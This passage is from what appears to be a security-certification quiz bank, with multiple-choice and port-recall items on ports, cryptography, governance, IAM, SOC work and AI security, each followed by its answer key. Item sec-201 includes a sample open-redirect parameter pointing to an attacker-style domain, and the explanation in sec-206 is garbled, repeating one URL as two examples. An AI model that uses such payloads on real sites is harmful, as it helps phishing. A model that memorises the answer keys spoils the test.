      prompt: "Which endpoint hardening mechanism blocks unauthorized executables and scripts from running unless they appear on an approved cryptographic hash or publisher list?",
      options: [
        "Application Allowlisting",
        "Disk Defragmentation",
        "System Restore",
        "Screensaver Lock"
      ],
      answerIndex: 0,
      explanation: "Application allowlisting enforces a default-deny execution policy so unknown malware binaries cannot launch."
    },
    {
      id: "sec-156",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which compliance standard governs the secure handling, storage, and transmission of cardholder payment data for merchants and processors?",
      options: [
        "PCI DSS",
        "HIPAA",
        "FERPA",
        "GLBA"
      ],
      answerIndex: 0,
      explanation: "The Payment Card Industry Data Security Standard (PCI DSS) mandates technical and operational controls for organizations handling credit card data."
    },
    {
      id: "sec-157",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which security audit report evaluates a cloud or SaaS service organization's internal controls over security, availability, and confidentiality over an observation period?",
      options: [
        "SOC 2 Type II",
        "SOC 1 Type I",
        "ISO 9001",
        "NIST SP 800-37"
      ],
      answerIndex: 0,
      explanation: "SOC 2 Type II tests both the design and operating effectiveness of Trust Services Criteria controls over a 6-to-12-month window."
    },
    {
      id: "sec-158",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which document serves as a non-binding expression of shared intent or partnership between two organizations before a formal legally binding contract is signed?",
      options: [
        "MOU (Memorandum of Understanding)",
        "SLA (Service Level Agreement)",
        "MSA (Master Services Agreement)",
        "BPA (Business Partnership Agreement)"
      ],
      answerIndex: 0,
      explanation: "An MOU outlines mutual goals and cooperation terms without creating enforceable financial obligations."
    },
    {
      id: "sec-159",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP/TCP port number used by NetBIOS Name Service (NBNS):",
      answers: ["137"],
      explanation: "NetBIOS Name Service operates on port 137 (Datagram Service uses 138, Session Service uses 139)."
    },
    {
      id: "sec-160",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used by Oracle Database listener connections:",
      answers: ["1521"],
      explanation: "Oracle Net Listener listens on TCP port 1521 by default."
    },
    {
      id: "sec-161",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP/UDP port number used by SIP (Session Initiation Protocol) for unencrypted VoIP signaling:",
      answers: ["5060"],
      explanation: "Standard SIP signaling uses port 5060, while encrypted SIPS (SIP over TLS) uses TCP port 5061."
    },
    {
      id: "sec-162",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP port number used by IKE (Internet Key Exchange) for IPsec VPN negotiation:",
      answers: ["500"],
      explanation: "IKE negotiates IPsec Security Associations over UDP port 500 (and UDP 4500 when NAT-Traversal is active)."
    },
    {
      id: "sec-163",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for MQTT over TLS (IoT messaging):",
      answers: ["8883"],
      explanation: "Encrypted MQTT uses TCP port 8883, whereas unencrypted MQTT uses TCP port 1883."
    },
    {
      id: "sec-164",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "An enterprise deploys an autonomous AI coding agent with direct write access to production repositories and cloud IAM roles. Which risk occurs if an attacker hijacks the agent's context to execute unauthorized destructive API calls?",
      options: [
        "Excessive Agency / Agentic Tool Abuse",
        "ARP Cache Poisoning",
        "Bluejacking",
        "VLAN Hopping"
      ],
      answerIndex: 0,
      explanation: "Excessive agency happens when an AI agent is granted overly broad permissions or unverified tool execution without human-in-the-loop approval."
    },
    {
      id: "sec-165",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "Which defensive guardrail inspects both user inputs and LLM outputs in real time to block jailbreak patterns, toxic content, and PII leakage?",
      options: [
        "AI Guardrails / LLM Firewall",
        "Spanning Tree Protocol (STP)",
        "Port Mirroring (SPAN)",
        "RAID 1 Mirroring"
      ],
      answerIndex: 0,
      explanation: "LLM guardrails filter incoming prompts for injection attempts and redact sensitive data from generated responses."
    },
    {
      id: "sec-166",
      domain: "Architecture & Zero Trust",
      type: "mc",
      prompt: "Which software-defined perimeter concept hides internal applications behind an identity-aware proxy so unauthenticated users cannot even see or scan the server's IP port?",
      options: [
        "ZTNA (Zero Trust Network Access)",
        "Legacy Split-Tunnel VPN",
        "Public DMZ Port Forwarding",
        "Anonymous FTP"
      ],
      answerIndex: 0,
      explanation: "ZTNA authenticates user identity and device posture before brokering per-application access, keeping resources dark to unauthorized scanners."
    },
    {
      id: "sec-167",
      domain: "Architecture & Zero Trust",
      type: "mc",
      prompt: "Which security control places an intermediate hardened server inside a network boundary that administrators must SSH or RDP into first before accessing sensitive production systems?",
      options: [
        "Jump Server (Bastion Host)",
        "Honeypot",
        "RADIUS Proxy",
        "DHCP Relay"
      ],
      answerIndex: 0,
      explanation: "A hardened jump host centralizes, monitors, and restricts administrative access into isolated network zones."
    },
    {
      id: "sec-168",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which IAM security practice discovers and disables forgotten user accounts belonging to former employees or contractors that were never removed?",
      options: [
        "Access Recertification / Account Auditing",
        "Credential Stuffing",
        "Key Escrow",
        "Split Tunneling"
      ],
      answerIndex: 0,
      explanation: "Periodic access reviews and automated offboarding eliminate orphaned accounts that attackers frequently target."
    },
    {
      id: "sec-169",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which authentication factor category does a behavioral keystroke dynamics profile or gait recognition sensor represent?",
      options: [
        "Something You Do (Behavioral Biometrics)",
        "Something You Know",
        "Something You Have",
        "Somewhere You Are"
      ],
      answerIndex: 0,
      explanation: "Behavioral biometrics verify unique user patterns such as typing rhythm, mouse movement, or walking gait."
    },
    {
      id: "sec-170",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "In biometric authentication systems, what is the point where the False Acceptance Rate (FAR) equals the False Rejection Rate (FRR)?",
      options: [
        "CER (Crossover Error Rate / Equal Error Rate)",
        "MTTR (Mean Time to Recover)",
        "ARO (Annualized Rate of Occurrence)",
        "TTL (Time to Live)"
      ],
      answerIndex: 0,
      explanation: "A lower Crossover Error Rate (CER) indicates higher overall accuracy in a biometric authentication system."
    },
    {
      id: "sec-171",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which asymmetric encryption algorithm relies on the mathematical difficulty of factoring the product of two large prime numbers?",
      options: [
        "RSA",
        "ECC (Elliptic Curve Cryptography)",
        "AES-256",
        "ChaCha20"
      ],
      answerIndex: 0,
      explanation: "RSA security is based on prime factorization, whereas ECC relies on the elliptic-curve discrete logarithm problem."
    },
    {
      id: "sec-172",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which high-speed stream cipher is frequently paired with Poly1305 in TLS 1.3 to provide fast authenticated encryption on mobile devices lacking hardware AES acceleration?",
      options: [
        "ChaCha20-Poly1305",
        "RC4-MD5",
        "DES-ECB",
        "Blowfish"
      ],
      answerIndex: 0,
      explanation: "ChaCha20-Poly1305 is a modern AEAD cipher suite in TLS 1.3 prized for speed and constant-time resistance to cache-timing attacks."
    },
    {
      id: "sec-173",
      domain: "Cryptography",
      type: "mc",
      prompt: "What happens when a digital certificate is added to a Certificate Revocation List (CRL) or marked revoked in OCSP?",
      options: [
        "Clients reject the certificate as untrusted even though its expiration date has not passed yet",
        "The certificate's validity period is automatically extended by one year",
        "The private key is published publicly on DNS",
        "The certificate downgrades from TLS 1.3 to SSLv3"
      ],
      answerIndex: 0,
      explanation: "Revocation invalidates a compromised or misissued certificate immediately prior to its scheduled expiration date."
    },
     {
      id: "sec-174",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which process converts raw log entries from firewalls, Windows endpoints, and cloud APIs into standardized field names (such as `src_ip` and `user`) inside a SIEM?",
      options: [
        "Log Normalization / Parsing",
        "Log Sinkholing",
        "Data Tokenization",
        "Packet Fragmentation"
      ],
      answerIndex: 0,
      explanation: "Log normalization maps disparate vendor log formats into a unified schema so correlation rules can query across all sources."
    },
    {
      id: "sec-175",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which security testing exercise pits an internal defensive team (Blue Team) against a simulated adversary team (Red Team) while a neutral team (White Team) observes and scores?",
      options: [
        "Purple Team / Full-Scope Adversarial Exercise",
        "Tabletop Walkthrough",
        "Static Code Audit",
        "Compliance Checklist Review"
      ],
      answerIndex: 0,
      explanation: "Collaborative Red/Blue/White exercises test real-world detection and response capabilities under realistic attack pressure."
    },
    {
      id: "sec-176",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which vulnerability scoring metric measures the intrinsic technical severity of a flaw (such as attack vector, complexity, and CIA impact) before considering environment or temporal factors?",
      options: [
        "CVSS Base Score",
        "CVSS Environmental Score",
        "ALE (Annualized Loss Expectancy)",
        "RPO (Recovery Point Objective)"
      ],
      answerIndex: 0,
      explanation: "The CVSS Base metric group captures the constant technical characteristics of a vulnerability independent of where it is deployed."
    },
    {
      id: "sec-177",
      domain: "Security Operations",
      type: "mc",
      prompt: "During incident response, which phase focuses on removing malware binaries, closing exploited backdoors, and resetting compromised credentials before restoring systems to production?",
      options: [
        "Eradication",
        "Preparation",
        "Detection and Analysis",
        "Lessons Learned"
      ],
      answerIndex: 0,
      explanation: "Eradication eliminates the root cause and attacker artifacts from the environment after containment is achieved."
    },
    {
      id: "sec-178",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which threat intelligence feed format delivers real-time indicators of compromise (malicious IPs, file hashes, domains) directly into a firewall or SIEM for automated blocking?",
      options: [
        "Automated IOC / Threat Intelligence Feed (STIX/TAXII)",
        "Annual Financial Audit Report",
        "Acceptable Use Policy PDF",
        "Network Topology Diagram"
      ],
      answerIndex: 0,
      explanation: "Machine-readable threat intelligence feeds allow security tools to automatically ingest and alert on known malicious observables."
    },
    {
      id: "sec-179",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "An organization evaluates a low-likelihood, low-impact risk and formally documents executive sign-off to live with the risk because mitigation costs exceed potential losses. Which strategy is this?",
      options: [
        "Risk Acceptance",
        "Risk Avoidance",
        "Risk Transference",
        "Risk Mitigation"
      ],
      answerIndex: 0,
      explanation: "Risk acceptance acknowledges a risk within appetite limits without implementing new controls, backed by formal management approval."
    },
    {
      id: "sec-180",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which risk assessment approach uses descriptive ratings (such as High, Medium, Low) based on expert judgment and impact matrices rather than exact dollar figures?",
      options: [
        "Qualitative Risk Analysis",
        "Quantitative Risk Analysis",
        "Monte Carlo Financial Simulation",
        "SLE/ALE Actuarial Modeling"
      ],
      answerIndex: 0,
      explanation: "Qualitative analysis ranks risks using subjective scales (Low/Medium/High), whereas quantitative analysis uses monetary values and probabilities."
    },
    {
      id: "sec-181",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which security governance artifact defines mandatory, high-level rules set by executive leadership (such as 'All laptops must use full-disk encryption')?",
      options: [
        "Security Policy",
        "Step-by-Step Standard Operating Procedure (SOP)",
        "Optional Best-Practice Guideline",
        "Firewall Rule Comment"
      ],
      answerIndex: 0,
      explanation: "Policies establish mandatory high-level organizational mandates, whereas standards, procedures, and guidelines define implementation details."
    },
    {
      id: "sec-182",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which privacy principle requires organizations to collect and retain only the minimum amount of personal data strictly necessary to fulfill a stated business purpose?",
      options: [
        "Data Minimization",
        "Data Maximization",
        "Data Replication",
        "Data Federation"
      ],
      answerIndex: 0,
      explanation: "Data minimization reduces breach exposure and regulatory liability by avoiding unnecessary collection or hoarding of PII."
    },
    {
      id: "sec-183",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which regulatory concept governs where personal or financial data must physically reside and be processed based on national or regional laws (such as EU citizen data staying inside the EEA)?",
      options: [
        "Data Sovereignty / Data Residency",
        "Data Deduplication",
        "Data Striping",
        "Data Normalization"
      ],
      answerIndex: 0,
      explanation: "Data sovereignty subjects stored data to the laws and jurisdiction of the country or region where the servers are located."
    },
    {
      id: "sec-184",
      domain: "Application & Endpoint Security",
      type: "mc",
      prompt: "Which software security practice runs untrusted applications or suspicious email attachments inside an isolated, restricted virtual environment to observe their behavior safely?",
      options: [
        "Sandboxing",
        "Overclocking",
        "Load Balancing",
        "Port Forwarding"
      ],
      answerIndex: 0,
      explanation: "Sandboxing isolates execution from the host operating system so malicious behavior can be analyzed or blocked without risking infection."
    },
    {
      id: "sec-185",
      domain: "Application & Endpoint Security",
      type: "mc",
      prompt: "Which mobile security capability allows an administrator to lock, locate, or erase corporate data on a lost or stolen employee smartphone remotely?",
      options: [
        "MDM (Mobile Device Management) Remote Wipe",
        "NFC Pairing",
        "Bluetooth Tethering",
        "Split DNS"
      ],
      answerIndex: 0,
      explanation: "MDM platforms enforce device policies, encryption, and selective or full remote wipe commands for lost mobile endpoints."
    },
    {
      id: "sec-186",
      domain: "Application & Endpoint Security",
      type: "mc",
      prompt: "Which hardware firmware security feature verifies cryptographic signatures of the bootloader and OS kernel at startup to prevent rootkits from loading before the OS?",
      options: [
        "UEFI Secure Boot",
        "PXE Network Boot",
        "Legacy BIOS POST",
        "Wake-on-LAN"
      ],
      answerIndex: 0,
      explanation: "Secure Boot checks digital signatures against trusted keys stored in UEFI firmware, blocking unauthorized bootloaders or bootkits."
    },
    {
      id: "sec-187",
      domain: "Application & Endpoint Security",
      type: "mc",
      prompt: "Which software bill artifact lists every open-source library, dependency, and component version compiled into an application to simplify supply-chain vulnerability tracking?",
      options: [
        "SBOM (Software Bill of Materials)",
        "SLA (Service Level Agreement)",
        "SOW (Statement of Work)",
        "SOP (Standard Operating Procedure)"
      ],
      answerIndex: 0,
      explanation: "An SBOM provides a complete inventory of third-party software components so teams can immediately tell if a new CVE affects their apps."
    },
    {
      id: "sec-188",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP port number used by DHCP clients to receive IP address assignments from a DHCP server:",
      answers: ["68"],
      explanation: "DHCP servers listen on UDP port 67 and send replies to DHCP clients on UDP port 68."
    },
      {
      id: "sec-189",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for HTTP over an explicit proxy or alternate web server (HTTP-Alt):",
      answers: ["8080"],
      explanation: "TCP port 8080 is commonly used for HTTP web proxies, Tomcat servers, and alternate web services."
    },
    {
      id: "sec-190",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for BGP (Border Gateway Protocol) internet routing:",
      answers: ["179"],
      explanation: "BGP peers establish routing sessions over TCP port 179."
    },
    {
      id: "sec-191",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP port number used for L2TP (Layer 2 Tunneling Protocol):",
      answers: ["1701"],
      explanation: "L2TP uses UDP port 1701 for tunnel setup and is typically paired with IPsec for encryption."
    },
    {
      id: "sec-192",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default UDP port number used for RADIUS accounting logs:",
      answers: ["1813"],
      explanation: "RADIUS uses UDP port 1812 for authentication/authorization and UDP port 1813 for accounting records."
    },
    {
      id: "sec-193",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used for FTP active-mode data transfers:",
      answers: ["20"],
      explanation: "FTP uses TCP port 21 for control commands and TCP port 20 for active-mode data streams."
    },
    {
      id: "sec-194",
      domain: "Network Security",
      type: "mc",
      prompt: "Which network design principle prevents traffic from two separate client VLANs from crossing each other at Layer 2 unless explicitly routed through a firewall?",
      options: [
        "VLAN Segmentation with Inter-VLAN ACLs",
        "Hub Bridging",
        "Promiscuous Port Mirroring",
        "Flat Subnetting"
      ],
      answerIndex: 0,
      explanation: "VLANs isolate Layer 2 broadcast domains, forcing inter-VLAN traffic through a Layer 3 firewall or router ACL."
    },
    {
      id: "sec-195",
      domain: "Network Security",
      type: "mc",
      prompt: "Which IPsec mode encrypts the ENTIRE original IP packet (including the original IP header) and encapsulates it inside a new IP header for site-to-site VPN gateways?",
      options: [
        "Tunnel Mode",
        "Transport Mode",
        "Split Mode",
        "Bridge Mode"
      ],
      answerIndex: 0,
      explanation: "IPsec Tunnel Mode encrypts the full original IP packet and adds a new outer IP header, making it standard for site-to-site VPNs."
    },
    {
      id: "sec-196",
      domain: "Network Security",
      type: "mc",
      prompt: "Which wireless attack exploits a flaw in the Wi-Fi Protected Setup (WPS) 8-digit PIN authentication mechanism to recover the WPA2 passphrase in hours?",
      options: [
        "WPS PIN Brute-Force (Reaver/Pixie Dust)",
        "Evil Twin Captive Portal",
        "Bluetooth Bluebugging",
        "RFID Skimming"
      ],
      answerIndex: 0,
      explanation: "WPS splits an 8-digit PIN into two halves validated separately, allowing offline/online brute-force recovery; disabling WPS mitigates it."
    },
    {
      id: "sec-197",
      domain: "Network Security",
      type: "mc",
      prompt: "Which device or sensor sits passively on a network TAP or SPAN port to inspect traffic copies and raise alerts without sitting inline to block packets?",
      options: [
        "NIDS (Network Intrusion Detection System)",
        "NIPS (Network Intrusion Prevention System)",
        "Inline WAF",
        "Reverse Proxy"
      ],
      answerIndex: 0,
      explanation: "An out-of-band NIDS monitors mirrored traffic passively to detect threats without adding latency or single-point-of-failure risk."
    },
    {
      id: "sec-198",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "An attacker compromises a legitimate user's mobile phone number by convincing a wireless carrier to port the number to an attacker-controlled SIM card so they can intercept SMS 2FA codes. What is this attack?",
      options: [
        "SIM Swapping",
        "Bluesnarfing",
        "Juice Jacking",
        "Evil Twin"
      ],
      answerIndex: 0,
      explanation: "SIM swapping hijacks SMS-based authentication codes and calls; phishing-resistant MFA or authenticator apps prevent it."
    },
    {
      id: "sec-199",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "Which physical/hardware attack uses a compromised public USB charging station to install malware or extract data from an unlocked smartphone over the USB data pins?",
      options: [
        "Juice Jacking",
        "Shoulder Surfing",
        "Tailgating",
        "Dumpster Diving"
      ],
      answerIndex: 0,
      explanation: "Juice jacking abuses malicious USB charging kiosks; USB data blockers ('charge-only' cables) prevent data transfer."
    },
    {
      id: "sec-200",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "An attacker sends targeted spear-phishing emails impersonating a company's CEO to trick the CFO into wiring funds to a fraudulent overseas account. What is this specific scam?",
      options: [
        "Whaling / Business Email Compromise (BEC)",
        "Vishing",
        "Watering Hole",
        "Typosquatting"
      ],
      answerIndex: 0,
      explanation: "Whaling targets senior executives (C-suite), often combined with Business Email Compromise (BEC) to authorize fraudulent transfers."
    },
    {
      id: "sec-201",
      domain: "Threats & Vulnerabilities",
      type: "mc",
      prompt: "Which vulnerability occurs when a web application trusts user-supplied URL parameters to redirect visitors to an arbitrary external phishing domain (`?next=https://evil.test`)?",
      options: [
        "Open Redirect",
        "SQL Injection",
        "Buffer Overflow",
        "ARP Spoofing"
      ],
      answerIndex: 0,
      explanation: "Open redirects abuse a trusted domain's URL structure to forward victims seamlessly to malicious external sites."
    },
    {
      id: "sec-202",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "An organization fine-tunes an internal LLM on confidential HR salaries and legal memos without output filtering, allowing regular employees to query sensitive facts memorized by the model. Which risk is this?",
      options: [
        "Sensitive Information Disclosure / Training Data Memorization",
        "SYN Flood",
        "DNS Amplification",
        "MAC Flooding"
      ],
      answerIndex: 0,
      explanation: "LLMs trained or fine-tuned on sensitive records without access controls or output redaction can leak confidential training data."
    },
    {
      id: "sec-203",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which password policy practice checks newly chosen user passwords against a database of millions of previously breached credentials rather than forcing arbitrary 60-day resets?",
      options: [
        "Banned Password List Screening (NIST SP 800-63B)",
        "Cleartext Password Storage",
        "Shared Service Accounts",
        "Anonymous Guest Logins"
      ],
      answerIndex: 0,
      explanation: "Modern NIST guidelines favor long passphrases screened against known breached password lists over frequent forced rotations."
    },
    {
      id: "sec-204",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which PKI role validates the identity of certificate applicants before instructing the Certificate Authority (CA) to issue a digital certificate?",
      options: [
        "Registration Authority (RA)",
        "Certificate Revocation List (CRL)",
        "Key Escrow Agent",
        "DHCP Relay"
      ],
      answerIndex: 0,
      explanation: "The Registration Authority (RA) verifies applicant identity and handles enrollment requests on behalf of the CA."
    },
    {
      id: "sec-205",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which TLS certificate type secures multiple unrelated domain names (such as `example.com`, `portal.example.org`, and `mail.example.net`) within a single certificate?",
      options: [
        "SAN (Subject Alternative Name) Certificate",
        "Self-Signed Root Certificate",
        "Code Signing Certificate",
        "Client Authentication Smartcard Cert"
      ],
      answerIndex: 0,
      explanation: "SAN certificates list multiple distinct hostnames or FQDNs inside the Subject Alternative Name extension."
    },
    {
      id: "sec-206",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which TLS certificate type uses an asterisk (`*.example.com`) to secure unlimited first-level subdomains under a single base domain?",
      options: [
        "Wildcard Certificate",
        "Extended Validation (EV) Single-Domain Cert",
        "Code Signing Certificate",
        "Object Signing Certificate"
      ],
      answerIndex: 0,
      explanation: "A wildcard certificate covers `*.example.com` (such as `https://example.com` and `https://example.com`) with one key pair."
    },
    {
      id: "sec-207",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which cryptographic mechanism splits a master recovery key into multiple shares distributed among different executives so no single person can decrypt archived data alone?",
      options: [
        "Key Escrow / M-of-N Split Knowledge",
        "Salting",
        "Steganography",
        "Certificate Stapling"
      ],
      answerIndex: 0,
      explanation: "M-of-N key escrow requires a threshold number of custodians to combine key shares before recovering encrypted keys."
    },
    {
      id: "sec-208",
      domain: "Cryptography",
      type: "mc",
      prompt: "Which cryptographic primitive ensures that modifying even a single bit of a 10 GB ISO image produces a completely different fixed-length output fingerprint (Avalanche Effect)?",
      options: [
        "Cryptographic Hash Function (e.g., SHA-256)",
        "Base64 Encoding",
        "Symmetric Stream Cipher",
        "XOR Masking"
      ],
      answerIndex: 0,
      explanation: "Cryptographic hash functions are deterministic, one-way, collision-resistant, and exhibit the avalanche effect."
    },
    {
      id: "sec-209",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which vulnerability management feed or catalog maintained by CISA tracks software flaws that have confirmed active exploitation in the wild and require urgent federal remediation?",
      options: [
        "KEV (Known Exploited Vulnerabilities) Catalog",
        "OWASP Top 10",
        "MITRE D3FEND Matrix",
        "IANA Port Registry"
      ],
      answerIndex: 0,
      explanation: "CISA's KEV catalog flags CVEs actively leveraged by threat actors so defenders prioritize real-world risk immediately."
    },
    {
      id: "sec-210",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which open-source rule format lets SOC analysts write standardized detection signatures that translate across multiple SIEM platforms (such as Splunk, Elastic, and Sentinel)?",
      options: [
        "Sigma Rules",
        "YARA Rules",
        "Snort Rules",
        "ACL Rules"
      ],
      answerIndex: 0,
      explanation: "Sigma is a generic, vendor-agnostic YAML signature format for SIEM log detections (YARA is for malware files/memory; Snort is for network packets)."
    },
    {
      id: "sec-211",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which pattern-matching rule language is specifically used by malware analysts and EDR tools to identify and classify malicious files based on binary strings and byte sequences?",
      options: [
        "YARA",
        "Sigma",
        "SQL",
        "RegEx CSS"
      ],
      answerIndex: 0,
      explanation: "YARA rules scan files and process memory for specific hexadecimal or text signatures belonging to malware families."
    },
    {
      id: "sec-212",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which incident response document or exercise walks key stakeholders verbally through a simulated breach scenario around a conference table without touching production systems?",
      options: [
        "Tabletop Exercise",
        "Red Team Full-Scope Penetration Test",
        "Live Failover Cutover",
        "Fuzz Testing"
      ],
      answerIndex: 0,
      explanation: "Tabletop exercises test communication plans, decision roles, and playbooks in a low-risk discussion format."
    },
    {
      id: "sec-213",
      domain: "Security Operations",
      type: "mc",
      prompt: "Which security control strips active macros, scripts, and embedded exploits from incoming email attachments by rebuilding clean PDF or Office copies before delivery?",
      options: [
        "CDR (Content Disarm and Reconstruction)",
        "FIM (File Integrity Monitoring)",
        "NAC (Network Access Control)",
        "RAID 5 Striping"
      ],
      answerIndex: 0,
      explanation: "CDR disassembles incoming files, removes executable active content, and reconstructs safe, clean files."
    },
    {
      id: "sec-214",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which third-party risk artifact is a standardized questionnaire (such as SIG or CAIQ) sent to prospective cloud vendors to evaluate their security posture before onboarding?",
      options: [
        "Vendor Security Assessment Questionnaire",
        "Rules of Engagement (RoE)",
        "Chain of Custody Form",
        "Incident Containment Runbook"
      ],
      answerIndex: 0,
      explanation: "Standardized vendor questionnaires assess third-party controls around encryption, access management, and incident response."
    },
    {
      id: "sec-215",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which security governance metric calculates the average time elapsed from when a security incident begins until the SOC detects it?",
      options: [
        "MTTD (Mean Time to Detect)",
        "MTTR (Mean Time to Recover/Respond)",
        "MTBF (Mean Time Between Failures)",
        "RPO (Recovery Point Objective)"
      ],
      answerIndex: 0,
      explanation: "MTTD measures detection speed, while MTTR measures how quickly the team contains and recovers from the incident."
    },
    {
      id: "sec-216",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which physical security control uses an interlocking two-door vestibule where the first door must close and lock before the second door opens to prevent tailgating?",
      options: [
        "Access Control Vestibule (Mantrap)",
        "Bollard",
        "Turnstile",
        "Faraday Cage"
      ],
      answerIndex: 0,
      explanation: "An access control vestibule traps unauthorized followers between two doors until identity verification succeeds."
    },
    {
      id: "sec-217",
      domain: "Governance & Risk",
      type: "mc",
      prompt: "Which physical security enclosure blocks electromagnetic and radio-frequency signals from entering or leaving a room, preventing wireless eavesdropping or remote wiping?",
      options: [
        "Faraday Cage",
        "Cable Lock",
        "Bollard",
        "Privacy Screen Filter"
      ],
      answerIndex: 0,
      explanation: "A Faraday cage shields sensitive hardware or forensic devices from Wi-Fi, cellular, Bluetooth, and RF signals."
    },
    {
      id: "sec-218",
      domain: "Ports & Protocols",
      type: "recall",
      prompt: "Type the default TCP port number used by RDP (Remote Desktop Protocol) — quick speed check:",
      answers: ["3389"],
      explanation: "RDP operates on port 3389 by default."
    },
       {
      id: "sec-219",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "An attacker reconstructs sensitive facial images or medical attributes of individuals from a machine learning model's output confidence scores alone. Which privacy attack is this?",
      options: [
        "Model Inversion Attack",
        "Data Poisoning",
        "ARP Spoofing",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "Model inversion abuses API query outputs to infer or reconstruct private features belonging to the training dataset."
    },
    {
      id: "sec-220",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "Which defensive technique adds calibrated mathematical noise to datasets or model outputs so individual records cannot be identified while preserving aggregate analytics?",
      options: [
        "Differential Privacy",
        "Base64 Encoding",
        "Split Tunneling",
        "Port Security"
      ],
      answerIndex: 0,
      explanation: "Differential privacy injects statistical noise to protect individual privacy against membership inference and reconstruction attacks."
    },
    {
      id: "sec-221",
      domain: "Threats & AI Security",
      type: "mc",
      prompt: "Which security risk occurs when an organization's developers unknowingly embed unvetted third-party AI foundation models containing hidden backdoor triggers (`trojanized weights`)?",
      options: [
        "AI Model Supply Chain Compromise",
        "VLAN Hopping",
        "DNS Cache Poisoning",
        "Smurf Attack"
      ],
      answerIndex: 0,
      explanation: "Downloading pre-trained weights from untrusted model repositories introduces supply chain risks such as embedded backdoors or serialized code execution."
    },
    {
      id: "sec-222",
      domain: "Architecture & Cloud Security",
      type: "mc",
      prompt: "Which cloud security posture tool continuously audits AWS, Azure, and GCP accounts for misconfigurations such as public S3 buckets, open security groups, and unencrypted volumes?",
      options: [
        "CSPM (Cloud Security Posture Management)",
        "SIEM",
        "WAF",
        "RADIUS"
      ],
      answerIndex: 0,
      explanation: "CSPM continuously monitors cloud control-plane configurations against compliance benchmarks and alerts on risky drift."
    },
    {
      id: "sec-223",
      domain: "Architecture & Cloud Security",
      type: "mc",
      prompt: "Which cloud workload protection capability scans container images, serverless functions, and virtual machines for runtime threats and vulnerable packages across hybrid environments?",
      options: [
        "CWPP (Cloud Workload Protection Platform)",
        "DHCP Snooping",
        "NAC",
        "KVM"
      ],
      answerIndex: 0,
      explanation: "CWPP secures cloud compute workloads (VMs, containers, and serverless functions) across build and runtime stages."
    },
    {
      id: "sec-224",
      domain: "Architecture & Cloud Security",
      type: "mc",
      prompt: "Which container security best practice prevents a compromised application inside a Docker container from gaining full root control over the underlying Linux host kernel?",
      options: [
        "Running containers as non-root users and dropping unnecessary Linux capabilities",
        "Mounting `/var/run/docker.sock` inside every container",
        "Running all containers with `--privileged` mode enabled",
        "Disabling host kernel security modules"
      ],
      answerIndex: 0,
      explanation: "Avoiding privileged mode and running as unprivileged UIDs limits blast radius if an attacker escapes or compromises a container."
    },
    {
      id: "sec-225",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which Active Directory attack occurs when an attacker steals an NTLM password hash from memory and authenticates to other systems without ever cracking the plaintext password?",
      options: [
        "Pass-the-Hash (PtH)",
        "Password Spraying",
        "Credential Stuffing",
        "Phishing"
      ],
      answerIndex: 0,
      explanation: "Pass-the-Hash replays a captured NTLM hash directly into Windows authentication protocols; Credential Guard helps block LSASS hash theft."
    },
    {
      id: "sec-226",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which Windows security feature uses virtualization-based security (VBS) to isolate NTLM hashes and Kerberos tickets inside a protected memory enclave so tools like Mimikatz cannot dump them?",
      options: [
        "Windows Defender Credential Guard",
        "Windows Firewall with Advanced Security",
        "BitLocker To Go",
        "Disk Cleanup"
      ],
      answerIndex: 0,
      explanation: "Credential Guard isolates secrets in a hardware-backed virtual container inaccessible even to local administrators."
    },
    {
      id: "sec-227",
      domain: "Identity & Access Management",
      type: "mc",
      prompt: "Which access control model assigns permissions strictly based on static firewall or router ACL conditions (such as source IP, destination port, or time window) rather than user identity?",
      options: [
        "Rule-Based Access Control",
        "Discretionary Access Control (DAC)",
        "Mandatory Access Control (MAC)",
